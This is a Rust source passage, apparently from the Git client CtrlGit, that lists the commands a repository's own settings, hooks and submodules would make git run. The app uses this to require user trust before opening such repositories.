//! Which repositories may run their own commands. A repository's own settings
//! (`.git/config`, the files it includes) and its hooks (`.git/hooks`) can name programs that git
//! runs while it only reads: a `.gitattributes` filter runs on `git status`, `core.fsmonitor` on
//! every command that looks at the working tree, `post-index-change` whenever git refreshes the
//! index. With `git` in a terminal that happens when the user types a command; CtrlGit reads a
//! repository as soon as it opens it, and again on every refresh. So a repository downloaded as
//! an archive, or copied from someone else, could run anything just by being opened.
//!
//! [`commands_run_by`] lists those commands without running any (`git config --list` runs
//! nothing). The app opens a repository that has some only once the user said to trust it
//! (`ctrlgit.security.trustedRepositories`, by [`trust_key`], so the worktrees of a repository
//! share its answer). Repositories without such commands, the common case, open directly.
//!
//! Counted with them, because git then works or connects where the repository chose: a
//! `core.worktree` that takes git's working tree out of the folder opened (git checks files out
//! and deletes them there), and a remote URL or URL rewrite that reads as an option.
//!
//! Not counted, because they are the user's own or well known: the user's global and system
//! settings; the Git LFS filters and hooks exactly as `git lfs install` writes them; a hook
//! identical to the one in the user's `init.templateDir`; a credential helper that is a plain
//! name (git runs `git credential-<name>` from the PATH; any other line, git runs with the
//! shell).

use std::collections::{HashMap, HashSet};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicUsize, Ordering};

use crate::git::gitdir::{GitDirs, list_folder};
use crate::trust_batch::{Answer, Asked, READ_TIMEOUT, UsersSettings};

/// A command a repository would have git run: where it is set, and what it runs.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RepoCommand {
    /// `core.fsmonitor`, `filter.evil.clean`, `hook post-index-change`, ...
    pub source: String,
    /// The command, or the hook's file.
    pub command: String,
    /// What it is, decided here from the setting's real key: the source is only what the
    /// question shows, and a subsection may hold anything (`hook.x: alias.y.command`).
    pub kind: CommandKind,
}

/// What a [`RepoCommand`] is, for the trust question: it shows every command and only the first
/// aliases, and says what a `core.worktree` elsewhere does. Read from the key git lists, never
/// from the source shown (release review of 2026-12-06, B1 and B2: a subsection with
/// `": alias."` in it hid a hook among the aliases left out, and a key cut at its sixth byte
/// inside a character closed the app).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum CommandKind {
    /// A setting git runs a command for, a hook, a remote file, or what could not be read:
    /// always shown.
    Runs,
    /// An alias (section `alias`, any case), listed only because the user's `help.autoCorrect`
    /// runs git's guess, which may be any alias. An alias git calls on its own
    /// (`alias.remote-<x>` for a remote helper it lacks) is [`CommandKind::Runs`].
    Alias,
    /// `core.worktree` taking git's working tree to another folder: no command, but git checks
    /// files out and discards them there.
    WorkingTreeElsewhere,
}

/// The name a repository is trusted under: its shared Git folder (`.git`, the same for all its
/// linked worktrees), canonical. When its worktrees have settings of their own
/// (`config.worktree`, of the main one or of a linked one), what the question listed in one is
/// not what the other runs (code review 2026-11-25, C1): then a linked worktree is trusted on
/// its own, under its own Git folder.
///
/// A folder whose `.git` leads to no Git folder CtrlGit can read (a link that leads nowhere, a
/// FIFO, a file that names no folder or is no `gitdir:` file) is asked about under that `.git`,
/// as an empty `.git` folder is: [`commands_run_by`] says its settings could not be read (screen
/// tests of 2026-12-01, defect 3: it opened half-read without a question). `None` when `root`
/// has no `.git`: an `lstat` more, only then.
///
/// One reached through `/proc` ([`crate::git::gitdir::goes_through_proc`]) is too: the folder it
/// leads CtrlGit to is not the one git uses, and may be a repository already trusted.
pub fn trust_key(root: &str) -> Option<String> {
    let Some(dirs) = crate::git::gitdir::resolve_git_dirs(Path::new(root))
        .filter(|_| !crate::git::gitdir::goes_through_proc(Path::new(root)))
    else {
        let dot_git = Path::new(root).join(".git");
        return std::fs::symlink_metadata(&dot_git)
            .is_ok()
            .then(|| dunce_canonical(Path::new(root)).join(".git"))
            .map(|key| key.to_string_lossy().into_owned());
    };
    let linked = dirs.git_dir != dirs.common_dir;
    let per_worktree = has_settings(&dirs.git_dir.join("config.worktree"))
        || has_settings(&dirs.common_dir.join("config.worktree"));
    let key = if linked && per_worktree {
        dunce_canonical(&dirs.git_dir)
    } else {
        dunce_canonical(&dirs.common_dir)
    };
    Some(key.to_string_lossy().into_owned())
}

/// The name what was found of the commands of the working tree at `root` is kept under for the
/// session: its own Git folder, canonical (each worktree has settings of its own). `None` when
/// `root` is not a working tree, or its Git folder is reached through `/proc`: the folder CtrlGit
/// finds there is another's, whose answer would be given for this one.
pub fn check_key(root: &str) -> Option<String> {
    let dirs = crate::git::gitdir::resolve_git_dirs(Path::new(root))
        .filter(|_| !crate::git::gitdir::goes_through_proc(Path::new(root)))?;
    Some(
        dunce_canonical(&dirs.git_dir)
            .to_string_lossy()
            .into_owned(),
    )
}

/// Whether `key` (a [`trust_key`]) is among the trusted ones.
pub fn is_trusted(trusted: &[String], key: &str) -> bool {
    trusted.iter().any(|t| same_path(t, key))
}

/// The commands the repository at `root` would have git run, from its own settings and hooks.
/// Empty for an ordinary repository. Runs nothing: one `git config --list` for the repository
/// opened, one more for the submodules of each level together ([`crate::trust_batch`]; one that
/// must be asked alone has its own), and a look at each one's hooks folder and index.
///
/// Its submodules count too, at any depth: git runs in them while CtrlGit only reads the
/// repository (the state of a submodule moved off its recorded commit is read with a `git
/// status` inside it), and a fetch goes into them (`fetch.recurseSubmodules`), with their own
/// settings and hooks. A submodule is what git takes for one (code review 2026-12-01, C2): a
/// folder `.gitmodules` lists or the index records as a gitlink (a repository embedded with
/// `git add`, which `git fetch` enters as well), when its `.git` is there; and every Git folder
/// under `modules/` of the Git folder, checked out or not (git fetches into one not checked out
/// when a commit fetched changes its gitlink, Git 2.36+), at any depth.
///
/// A repository counts only through the `.git` git takes (C1): a `.git` git skips (an empty
/// folder, a `HEAD` git does not take) is said not read, which asks.
///
/// Found to run none, the repositories in it that are not submodules are looked for, on a thread
/// ([`crate::trust_nested`]): one may become a submodule while it is open.
pub fn commands_run_by(root: &str) -> Vec<RepoCommand> {
    let top = Path::new(root);
    // Taken before the check reads the index: a change made meanwhile is seen by the refresh.
    let index = crate::trust_nested::index_stamp(top);
    let Checked { found, read } = check_all(root, true);
    if found.is_empty() {
        crate::trust_nested::begin(top, index, read);
    }
    found
}

/// [`commands_run_by`] of a repository that is not the one opened: nothing is looked for in it.
pub(crate) fn commands_run_in(root: &str) -> Vec<RepoCommand> {
    check_all(root, true).found
}

/// [`commands_run_by`] with a git for each repository, whatever their number: what the answers of
/// the batch are compared with in the tests.
#[doc(hidden)]
pub fn commands_run_by_asked_one_by_one(root: &str) -> Vec<RepoCommand> {
    check_all(root, false).found
}

fn check_all(root: &str, together: bool) -> Checked {
    let top = Path::new(root);
    let start = vec![Repository::WorkingTree(top.to_path_buf())];
    check(top, start, together).pop().unwrap_or_default()
}

/// The commands of the submodules at `paths` of the working tree `top` and of those in them, for
/// each: what [`commands_run_by`] would list of them. A git for each, or, for more than two, one
/// for all of a level and one for the user's settings.
pub(crate) fn commands_of_submodules(top: &Path, paths: &[PathBuf]) -> Vec<Vec<RepoCommand>> {
    let start = paths
        .iter()
        .map(|path| Repository::WorkingTree(top.join(path)))
        .collect();
    check(top, start, true)
        .into_iter()
        .map(|checked| checked.found)
        .collect()
}

/// The commands of the submodule whose Git folder is `clone`, under `modules/` of the repository
/// `top`: what [`commands_run_by`] would list of it.
pub(crate) fn commands_of_clone(top: &Path, clone: &Path) -> Vec<RepoCommand> {
    check(top, vec![Repository::GitFolder(clone.to_path_buf())], true)
        .pop()
        .unwrap_or_default()
        .found
}

/// What the check found from one of the repositories it started with.
#[derive(Default)]
struct Checked {
    found: Vec<RepoCommand>,
    /// The working trees read, its submodules included.
    read: Vec<PathBuf>,
}

/// What was found in a repository, and its submodules (indexes of the list of all).
#[derive(Default)]
struct Read {
    found: Vec<RepoCommand>,
    submodules: Vec<usize>,
    working_tree: Option<PathBuf>,
}

/// The commands of each repository of `start`, in the working tree `top` or `top` itself, and of
/// its submodules, a level at a time: those of a level are asked `together`.
fn check(top: &Path, start: Vec<Repository>, together: bool) -> Vec<Checked> {
    let common_dir =
        crate::git::gitdir::resolve_git_dirs(top).map(|dirs| dunce_canonical(&dirs.common_dir));
    let opened = Opened {
        top,
        common_dir: common_dir.as_deref(),
        folders_looked_at: AtomicUsize::new(0),
    };
    let canonical_top = dunce_canonical(top);
    let mut so_far = ReadSoFar::default();
    // How the batches are asked: the Git folder opened, as git's argument, and the user's
    // settings. None before the repository opened is read, or when each must be asked alone.
    let mut batch: Option<(String, UsersSettings)> = None;
    if together
        && start.len() > 2
        && let Some(dirs) = crate::git::gitdir::resolve_git_dirs(top)
    {
        let git_dir = git_dir_argument(&dirs);
        batch = crate::trust_batch::read_alone(top, &git_dir, None)
            .and_then(|settings| crate::trust_batch::users_settings(top, &git_dir, &settings))
            .map(|users| (git_dir, users));
    }
    let started = start.len();
    let mut all: Vec<Read> = std::iter::repeat_with(Read::default)
        .take(started)
        .collect();
    // Where each repository read is: another of `start` that leads to it runs its commands too.
    let mut read_at: HashMap<PathBuf, usize> = HashMap::new();
    let mut level: Vec<(usize, Repository)> = start.into_iter().enumerate().collect();
    for depth in 0.. {
        let looked_at = crate::worker_pool::map(&level, |(_, repository)| {
            or_not_read(repository, || git_folder_of(&opened, repository), Err)
        });
        let mut to_read: Vec<(usize, ToRead)> = Vec::new();
        for ((at, _), looked_at) in level.iter().zip(looked_at) {
            match looked_at {
                Ok(repository) => {
                    let place = (repository.canonical_tree.as_ref())
                        .unwrap_or(&repository.canonical_git_dir)
                        .clone();
                    if read_first_time(&mut so_far, &repository, &mut all[*at].found) {
                        read_at.insert(place, *at);
                        read_at
                            .entry(repository.canonical_git_dir.clone())
                            .or_insert(*at);
                        to_read.push((*at, repository));
                    } else if started > 1
                        && let Some(there) = read_at.get(&place)
                    {
                        all[*at].submodules.push(*there);
                    }
                }
                Err(found) => all[*at].found.extend(found),
            }
        }
        let answers = match &batch {
            Some((git_dir, users)) => {
                let asked: Vec<Asked<'_>> = to_read
                    .iter()
                    .map(|(_, repository)| Asked {
                        git_dir: &repository.dirs.git_dir,
                        alone: repository.dirs.git_dir != repository.dirs.common_dir
                            || !repository.reached_without_links(top, &canonical_top),
                        working_tree: repository.working_tree.as_deref(),
                    })
                    .collect();
                crate::trust_batch::read_together(top, git_dir, users, &asked)
            }
            None => vec![Answer::default(); to_read.len()],
        };
        let asked: Vec<(ToRead, Answer)> = to_read
            .iter()
            .map(|(_, repository)| repository.clone())
            .zip(answers)
            .collect();
        let read = crate::worker_pool::map(&asked, |(repository, answer)| {
            or_not_read(
                &repository.place(),
                || read_repository(&opened, repository, answer),
                |found| ReadRepository {
                    found,
                    ..Default::default()
                },
            )
        });
        let mut next = Vec::new();
        for ((at, repository), read) in to_read.iter().zip(read) {
            all[*at].found.extend(read.found);
            all[*at].working_tree = repository.working_tree.clone();
            if read.submodules.is_empty() {
                continue;
            }
            if depth >= MAX_SUBMODULE_DEPTH {
                all[*at].found.push(RepoCommand {
                    source: repository.named("submodules"),
                    command: format!(
                        "(could not be read: submodules nested more than {MAX_SUBMODULE_DEPTH} deep)"
                    ),
                    kind: CommandKind::Runs,
                });
                continue;
            }
            if depth == 0
                && together
                && batch.is_none()
                && let Some(settings) = &read.settings
            {
                let git_dir = git_dir_argument(&repository.dirs);
                batch = crate::trust_batch::users_settings(top, &git_dir, settings)
                    .map(|users| (git_dir, users));
            }
            for submodule in read.submodules {
                let place = all.len();
                all.push(Read::default());
                all[*at].submodules.push(place);
                next.push((place, submodule));
            }
        }
        if next.is_empty() {
            break;
        }
        level = next;
    }
    // Each repository's commands, then those of its submodules.
    (0..started)
        .map(|at| {
            let mut checked = Checked::default();
            let mut listed = HashSet::new();
            let mut to_list = vec![at];
            while let Some(at) = to_list.pop() {
                if !listed.insert(at) {
                    continue;
                }
                let read = &all[at];
                checked.found.extend(read.found.iter().cloned());
                checked.read.extend(read.working_tree.clone());
                to_list.extend(read.submodules.iter().rev());
            }
            checked
        })
        .collect()
}

/// `read`, or, when it panics, `repository` said not read: not read is not safe, the user is
/// asked.
fn or_not_read<R>(
    repository: &Repository,
    read: impl FnOnce() -> R,
    not_read: impl FnOnce(Vec<RepoCommand>) -> R,
) -> R {
    std::panic::catch_unwind(std::panic::AssertUnwindSafe(read)).unwrap_or_else(|_| {
        let place = match repository {
            Repository::WorkingTree(path) | Repository::GitFolder(path) => path,
        };
        not_read(vec![RepoCommand {
            source: "submodule".to_string(),
            command: format!("{} (its settings could not be read)", place.display()),
            kind: CommandKind::Runs,
        }])
    })
}

/// The repository opened, which the sources of the commands found are shown from, and how many
/// folders the check looked at.
struct Opened<'a> {
    /// Its working tree.
    top: &'a Path,
    /// Its common Git folder, canonical: the Git folders of `modules/` are shown from it.
    common_dir: Option<&'a Path>,
    /// The folders under `modules/` looked at, of every repository read.
    folders_looked_at: AtomicUsize,
}

/// The repositories [`commands_run_by`] read so far, canonical: each is read once, whatever
/// leads to it twice (two submodules sharing a Git folder, a link under `modules/` back to a
/// folder above).
#[derive(Default)]
struct ReadSoFar {
    /// The working trees read.
    working_trees: HashSet<PathBuf>,
    /// The Git folders read, with a working tree or alone.
    git_folders: HashSet<PathBuf>,
    /// How many reads.
    reads: usize,
}

/// Whether the repository is read now: a working tree (with its Git folder) not read yet, or,
/// without one, a Git folder read in no way yet; and fewer than [`MAX_REPOSITORIES_READ`] read.
/// A Git folder read alone first is read again with its working tree, which has what it lacks
/// (its submodules, a hooks folder of the working tree). When there are too many, it is said not
/// read (`found`).
fn read_first_time(
    so_far: &mut ReadSoFar,
    repository: &ToRead,
    found: &mut Vec<RepoCommand>,
) -> bool {
    let first = match &repository.canonical_tree {
        Some(working_tree) => !so_far.working_trees.contains(working_tree),
        None => !so_far.git_folders.contains(&repository.canonical_git_dir),
    };
    if !first {
        return false;
    }
    if so_far.reads >= MAX_REPOSITORIES_READ {
        found.push(RepoCommand {
            source: repository.named("settings"),
            command: format!(
                "(could not be read: more than {MAX_REPOSITORIES_READ} repositories and submodule Git folders)"
            ),
            kind: CommandKind::Runs,
        });
        return false;
    }
    so_far.reads += 1;
    if let Some(working_tree) = &repository.canonical_tree {
        so_far.working_trees.insert(working_tree.clone());
    }
    so_far
        .git_folders
        .insert(repository.canonical_git_dir.clone());
    true
}

/// How many repositories (the one opened and its submodules' Git folders) the check reads at
/// most: each is a few files opened, and may be a git process.
const MAX_REPOSITORIES_READ: usize = 1000;

/// How deep submodules of submodules are looked into; deeper ones are said not read.
const MAX_SUBMODULE_DEPTH: usize = 16;

/// A repository the check reads: a working tree, or a Git folder of `modules/` that may have
/// none.
enum Repository {
    WorkingTree(PathBuf),
    GitFolder(PathBuf),
}

/// A repository whose Git folder git takes.
#[derive(Clone)]
struct ToRead {
    /// What its sources start with: empty for the repository opened.
    prefix: String,
    dirs: GitDirs,
    working_tree: Option<PathBuf>,
    canonical_git_dir: PathBuf,
    canonical_tree: Option<PathBuf>,
}

impl ToRead {
    fn named(&self, source: &str) -> String {
        format!("{}{source}", self.prefix)
    }

    /// Whether no link is on the way to its folders, from the working tree opened (`top`) for
    /// those in it: any git reads the same files there, whatever folder it starts in.
    fn reached_without_links(&self, top: &Path, canonical_top: &Path) -> bool {
        let no_link = |path: &Path, canonical: &Path| match path.strip_prefix(top) {
            Ok(inside) => canonical_top.join(inside) == canonical,
            Err(_) => without_verbatim_prefix(path) == without_verbatim_prefix(canonical),
        };
        no_link(&self.dirs.git_dir, &self.canonical_git_dir)
            && match (&self.working_tree, &self.canonical_tree) {
                (Some(tree), Some(canonical)) => no_link(tree, canonical),
                _ => true,
            }
    }

    fn place(&self) -> Repository {
        match &self.working_tree {
            Some(tree) => Repository::WorkingTree(tree.clone()),
            None => Repository::GitFolder(self.dirs.git_dir.clone()),
        }
    }
}

/// The Git folder of `repository`, or why it is not read.
fn git_folder_of(opened: &Opened<'_>, repository: &Repository) -> Result<ToRead, Vec<RepoCommand>> {
    match repository {
        Repository::WorkingTree(dir) => git_folder_of_working_tree(opened, dir),
        Repository::GitFolder(folder) => git_folder_alone(opened, folder),
    }
}

/// [`git_folder_of`] the working tree at `dir`.
fn git_folder_of_working_tree(opened: &Opened<'_>, dir: &Path) -> Result<ToRead, Vec<RepoCommand>> {
    let prefix = dir
        .strip_prefix(opened.top)
        .ok()
        .filter(|rest| !rest.as_os_str().is_empty())
        .map(|rest| format!("submodule {}: ", rest.to_string_lossy().replace('\\', "/")))
        .unwrap_or_default();
    let named = |source: &str| format!("{prefix}{source}");
    // The Git folder named, never found by looking up from `dir`: git would go on to a
    // repository holding it (the one opened) when it refuses this one (its folders not
    // readable, as an archive can leave them), and would skip it when its owner is another user
    // (`safe.directory`), listing settings that are not its own.
    let dirs = crate::git::gitdir::resolve_git_dirs(dir);
    if crate::git::gitdir::goes_through_proc(dir) {
        return Err(not_read_settings_and_hooks(
            &named,
            "(could not be read: its .git goes through /proc, which is another folder for each program)",
        ));
    }
    // A `commondir` there but not read (over 1 MiB, not UTF-8, a FIFO): the settings and hooks
    // git uses are in the folder it names, which is not known, and every git started here reads
    // it, waiting for good on a FIFO. Not read is not safe, and no git runs (U1, and the
    // counter-review of phase 5b).
    if dirs.as_ref().is_some_and(|d| {
        d.common_dir == d.git_dir && crate::git::gitdir::common_dir_unread(&d.git_dir)
    }) {
        return Err(not_read_settings_and_hooks(
            &named,
            "(could not be read: its commondir file is not one CtrlGit reads)",
        ));
    }
    // The `.git` git takes, or none (code review 2026-12-01, C1): git skips a `.git` folder that
    // is no Git directory and takes the folder itself for a bare repository, or goes on to the
    // repository above; `git --git-dir=<that .git> config --list` lists nothing of its own and
    // exits 0. Not read is not safe.
    match dirs {
        Some(dirs)
            if crate::git::exec::dot_git_of(dir) == crate::git::exec::DotGit::Taken
                && crate::git::exec::git_directory(&dirs.git_dir) == Some(true) =>
        {
            Ok(ToRead {
                prefix,
                canonical_git_dir: dunce_canonical(&dirs.git_dir),
                canonical_tree: Some(dunce_canonical(dir)),
                dirs,
                working_tree: Some(dir.to_path_buf()),
            })
        }
        _ => {
            // A permission is said as such: an archive or a copy can leave the `.git` closed to
            // the user, and "not a Git folder" sent them looking for a broken repository
            // (review 2026-12-01b, B7).
            let why = if access_denied(&dir.join(".git")) {
                "(could not be read: permission denied on its .git)"
            } else {
                "(could not be read: its .git is not a Git folder Git uses)"
            };
            Err(vec![RepoCommand {
                source: named("settings"),
                command: why.to_string(),
                kind: CommandKind::Runs,
            }])
        }
    }
}

/// What a repository read gave.
#[derive(Default)]
struct ReadRepository {
    found: Vec<RepoCommand>,
    /// The settings git lists for it, in every scope; `None` when it did not.
    settings: Option<Vec<Entry>>,
    submodules: Vec<Repository>,
}

/// The commands of `repository` and its submodules, with what the batch knows of it (`answer`).
fn read_repository(opened: &Opened<'_>, repository: &ToRead, answer: &Answer) -> ReadRepository {
    let mut found = Vec::new();
    let named = |source: &str| repository.named(source);
    let (dirs, working_tree) = (&repository.dirs, repository.working_tree.as_deref());
    let settings = match &answer.settings {
        Some(settings) => Some(settings.clone()),
        // The Git folder named, see `git_folder_of_working_tree`.
        None => crate::trust_batch::read_alone(
            working_tree.unwrap_or(opened.top),
            &git_dir_argument(dirs),
            working_tree.is_none().then_some(opened.top),
        ),
    };
    read_git_folder(
        opened,
        &named,
        dirs,
        working_tree,
        settings.as_deref(),
        &mut found,
    );
    let Some(dir) = working_tree else {
        if settings
            .as_deref()
            .is_some_and(|entries| working_tree_gone_elsewhere(opened, repository, entries))
        {
            found.push(RepoCommand {
                source: named("settings"),
                command: "(could not be read)".to_string(),
                kind: CommandKind::Runs,
            });
        }
        let submodules = module_git_folders(
            opened,
            dirs,
            &[dirs.git_dir.join("modules")],
            &named,
            &mut found,
        )
        .into_iter()
        .map(Repository::GitFolder)
        .collect();
        return ReadRepository {
            found,
            settings,
            submodules,
        };
    };
    let sha1 = !settings.iter().flatten().any(|e| {
        e.scope == "local"
            && e.key.eq_ignore_ascii_case("extensions.objectformat")
            && !e.value.eq_ignore_ascii_case("sha1")
    });
    // As git reads them for the fallback of the index: a partial clone reads the trees it lacks
    // from its remote, which nobody has trusted yet.
    let partial = settings.iter().flatten().any(|e| {
        let key = e.key.to_ascii_lowercase();
        key == "extensions.partialclone"
            || (key.starts_with("remote.") && key.ends_with(".promisor"))
    });
    let listed = match &answer.submodules {
        Some(paths) => paths.clone(),
        None => submodule_paths(dir).unwrap_or_else(|| {
            found.push(RepoCommand {
                source: named(".gitmodules"),
                command: "(could not be read)".to_string(),
                kind: CommandKind::Runs,
            });
            Vec::new()
        }),
    };
    let objects = Objects { sha1, partial };
    let subs = checked_out_submodules(dir, dirs, listed, objects, &named, &mut found);
    // Each Git folder of `modules/` once: one a submodule checked out uses is read with it.
    let read_with_their_working_tree: HashSet<PathBuf> = crate::worker_pool::map(&subs, |sub| {
        crate::git::gitdir::resolve_git_dirs(sub).map(|dirs| dunce_canonical(&dirs.git_dir))
    })
    .into_iter()
    .flatten()
    .collect();
    let mut submodules: Vec<Repository> = subs.into_iter().map(Repository::WorkingTree).collect();
    // `modules/` is a folder of each worktree's own Git folder: a linked worktree's submodules
    // are under `<common>/worktrees/<id>/modules` (counter-review of phase 1).
    let mut modules = vec![dirs.git_dir.join("modules")];
    if dirs.common_dir != dirs.git_dir {
        modules.push(dirs.common_dir.join("modules"));
    }
    submodules.extend(
        module_git_folders(opened, dirs, &modules, &named, &mut found)
            .into_iter()
            .filter(|folder| !read_with_their_working_tree.contains(&dunce_canonical(folder)))
            .map(Repository::GitFolder),
    );
    ReadRepository {
        found,
        settings,
        submodules,
    }
}

/// `--git-dir=<the Git folder of dirs>`, without Windows' `\\?\` prefix, which git may not take.
fn git_dir_argument(dirs: &GitDirs) -> String {
    format!(
        "--git-dir={}",
        crate::git::discover::simplify_verbatim_path(dirs.git_dir.clone()).display()
    )
}

/// Whether the user may not read `dot_git` (a `.git` folder or file) or the `HEAD` of a `.git`
/// folder: the system says "permission denied". Links are followed, as git follows them. Only a
/// regular file is opened: a FIFO there would be waited on for good. A few probes, only for a
/// `.git` git does not use.
fn access_denied(dot_git: &Path) -> bool {
    let denied = |error: &std::io::Error| error.kind() == std::io::ErrorKind::PermissionDenied;
    let file_denied = |file: &Path| match std::fs::metadata(file) {
        Ok(meta) => meta.is_file() && std::fs::File::open(file).is_err_and(|e| denied(&e)),
        Err(error) => denied(&error),
    };
    match std::fs::metadata(dot_git) {
        Ok(meta) if meta.is_dir() => {
            std::fs::read_dir(dot_git).is_err_and(|e| denied(&e))
                || file_denied(&dot_git.join("HEAD"))
        }
        Ok(_) => file_denied(dot_git),
        Err(error) => denied(&error),
    }
}

/// [`git_folder_of`] the Git folder `folder` of `modules/` (a submodule's, checked out or not:
/// a fetch goes into it).
fn git_folder_alone(opened: &Opened<'_>, folder: &Path) -> Result<ToRead, Vec<RepoCommand>> {
    let canonical = dunce_canonical(folder);
    let place = opened
        .common_dir
        .and_then(|common| canonical.strip_prefix(common).ok())
        .unwrap_or(&canonical)
        .to_string_lossy()
        .replace('\\', "/");
    let prefix = format!("submodule Git folder {place}: ");
    if crate::git::gitdir::git_folder_goes_through_proc(folder) {
        return Err(not_read_settings_and_hooks(
            &|source: &str| format!("{prefix}{source}"),
            "(could not be read: it goes through /proc, which is another folder for each program)",
        ));
    }
    // A folder of `modules/` git writes has no `commondir`; one that names another folder is not
    // one CtrlGit reads.
    if crate::git::exec::git_directory(folder) != Some(true)
        || std::fs::symlink_metadata(folder.join("commondir")).is_ok()
    {
        return Err(not_read_settings_and_hooks(
            &|source: &str| format!("{prefix}{source}"),
            "(could not be read: a Git folder there names another one in its commondir file)",
        ));
    }
    Ok(ToRead {
        prefix,
        dirs: GitDirs {
            git_dir: folder.to_path_buf(),
            common_dir: folder.to_path_buf(),
        },
        working_tree: None,
        canonical_git_dir: canonical,
        canonical_tree: None,
    })
}

/// "Could not be read" (`why`) for the settings and the hooks of a repository whose Git folder is
/// not known.
fn not_read_settings_and_hooks(named: &dyn Fn(&str) -> String, why: &str) -> Vec<RepoCommand> {
    ["settings", "hooks"]
        .into_iter()
        .map(|source| RepoCommand {
            source: named(source),
            command: why.to_string(),
            kind: CommandKind::Runs,
        })
        .collect()
}

/// The commands of the repository whose Git folders are `dirs` (its working tree
/// `working_tree`, if it has one): its own settings (`settings`, what git lists for it in every
/// scope, `None` when it did not), hooks set off by them, remote files and hooks.
fn read_git_folder(
    opened: &Opened<'_>,
    named: &dyn Fn(&str) -> String,
    dirs: &GitDirs,
    working_tree: Option<&Path>,
    settings: Option<&[Entry]>,
    found: &mut Vec<RepoCommand>,
) {
    let listed = settings.is_some();
    let entries = settings.unwrap_or_default();
    // Not read is not safe (code review 2026-11-25, C1): git may skip a Git directory it cannot
    // use (`core.repositoryformatversion=1` with an unknown `extensions.*`), listing none of its
    // settings and still exiting 0, while the in-process reads open it and its filters run.
    let own_listed = entries.iter().any(|e| e.scope == "local");
    let remotes = remotes_defined(entries);
    if !listed || (!own_listed && has_settings(&dirs.common_dir.join("config"))) {
        found.push(RepoCommand {
            source: named("settings"),
            command: "(could not be read)".to_string(),
            kind: CommandKind::Runs,
        });
    }

    // With the user's own `help.autoCorrect` running git's guess (code review 2026-12-01, A1),
    // git runs the repository's alias closest to a command it does not know (`git remote-foo`
    // for a URL `foo::…`), any alias.
    let aliases_run = autocorrect_runs(entries);
    // What a merge strategy starts in a new rebase or cherry-pick: the user's settings may name the
    // strategy, or an alias of theirs lead to one of the repository's.
    let by_a_strategy = started_by_a_strategy(entries);
    let rules_working_tree = working_tree.unwrap_or(opened.top);
    found.extend(
        entries
            .iter()
            .enumerate()
            .filter(|(_, e)| e.scope == "local" || e.scope == "worktree")
            .filter_map(|(at, e)| {
                let runs = by_a_strategy.contains(&at) && !e.value.trim().is_empty();
                let kind = if runs
                    || runs_a_command_in(Some(rules_working_tree), &remotes, &e.key, &e.value)
                {
                    CommandKind::Runs
                } else if aliases_run && is_alias(e) {
                    CommandKind::Alias
                } else {
                    return None;
                };
                Some(RepoCommand {
                    source: named(&e.key),
                    command: e.value.clone(),
                    kind,
                })
            }),
    );
    // The repository opened is bare: it has no files to check out, the worktrees beside it have
    // their own trees. Not a linked worktree, where git does not read `core.bare`, nor a
    // submodule, whose Git folder a checkout of the repository above can write.
    let bare = dirs.git_dir == dirs.common_dir
        && working_tree == Some(opened.top)
        && entries
            .iter()
            .rev()
            .filter(|e| e.scope == "local" || e.scope == "worktree")
            .find(|e| e.key.eq_ignore_ascii_case("core.bare"))
            .is_some_and(|e| {
                e.bare
                    || matches!(
                        e.value.to_ascii_lowercase().as_str(),
                        "true" | "yes" | "on" | "1"
                    )
            });
    let trees = std::iter::once(opened.top)
        .chain(working_tree)
        .filter(|_| !bare);
    let checked_out = crate::git::gitdir::CheckedOut::new(dirs, trees);
    let mut a_checkout_changes = |what: &str, why: &str| {
        found.push(RepoCommand {
            source: named("settings"),
            command: format!("{what} (could not be read: {why})"),
            kind: CommandKind::Runs,
        });
    };
    if checked_out.writes_in_the_git_folder() {
        a_checkout_changes(
            "the Git folder",
            "it is in the working tree, so the next checkout can change it",
        );
    }
    if let Some(dir) = working_tree
        && checked_out.changes_the_way_to_git(dir, dirs)
    {
        a_checkout_changes(".git", A_CHECKOUT_CHANGES);
    }
    for name in checked_out.links_in(dirs) {
        a_checkout_changes(&name, A_CHECKOUT_CHANGES);
    }
    if let Some(dir) = working_tree
        && let Some(elsewhere) = working_tree_elsewhere(dir, entries)
    {
        found.push(RepoCommand {
            source: named(&elsewhere.source),
            ..elsewhere
        });
    }
    found.extend(
        hooks_set_off_here(entries)
            .into_iter()
            .map(|hook| RepoCommand {
                source: named(&hook.source),
                ..hook
            }),
    );

    // Remotes defined by a file of the Git folder (`branches/<name>`, `remotes/<name>`, as git
    // did before its settings had remotes; it still reads them): a push to one runs what the
    // file names, a repository that came with this one included (counter-review of the
    // follow-up of phase 1). Any such file counts.
    found.extend(
        legacy_remote_files(&dirs.common_dir)
            .into_iter()
            .map(|remote| RepoCommand {
                source: named(&remote.source),
                ..remote
            }),
    );

    // Hooks: those of the folder git runs them from.
    if let Some(hooks) = hooks_folder(entries, dirs, working_tree) {
        // A folder of the working tree the user's `core.hooksPath` names (`.githooks`), or one
        // above it, can be a link through `/proc`.
        if crate::git::gitdir::leads_through_proc(&hooks) {
            found.push(RepoCommand {
                source: named("hooks"),
                command: "(could not be read: they go through /proc, which is another folder for each program)"
                    .to_string(),
                kind: CommandKind::Runs,
            });
            return;
        }
        // The user's template only: one the repository names in its own settings would hide
        // the hooks it copied there (phase 1 of the restructuring plan); that setting is listed
        // itself.
        let template_hooks = entries
            .iter()
            .rev()
            .filter(|e| e.scope != "local" && e.scope != "worktree")
            .find(|e| e.key.eq_ignore_ascii_case("init.templatedir"))
            .map(|e| crate::ssh::expand_home(&e.value).join("hooks"))
            .or_else(|| {
                std::env::var_os("GIT_TEMPLATE_DIR").map(|d| PathBuf::from(d).join("hooks"))
            });
        found.extend(
            hooks_in(opened.top, &hooks, template_hooks.as_deref(), &checked_out)
                .into_iter()
                .map(|hook| RepoCommand {
                    source: named(&hook.source),
                    ..hook
                }),
        );
    }
}

/// Why a link the check found is not trusted for what it leads to now.
const A_CHECKOUT_CHANGES: &str =
    "a link to the working tree, to nothing or to a file git writes: what it leads to can change";

/// The folder git runs this repository's hooks from, when the check lists them: the Git
/// folder's `hooks`, unless `core.hooksPath` is set (its last value that is not empty). Set by
/// the repository, it is listed with its settings. Set by the user (global, system) to a
/// relative path, it is a folder of each working tree (githooks(5): relative to where the hooks
/// run, the top of the working tree; the Git folder without one), so the hooks there are the
/// repository's, the ones it tracks included (code review 2026-12-01, M2). Set by the user to
/// an absolute path (`~/` and `%(prefix)/` included), the hooks are the user's own.
fn hooks_folder(entries: &[Entry], dirs: &GitDirs, working_tree: Option<&Path>) -> Option<PathBuf> {
    let Some(set) = entries
        .iter()
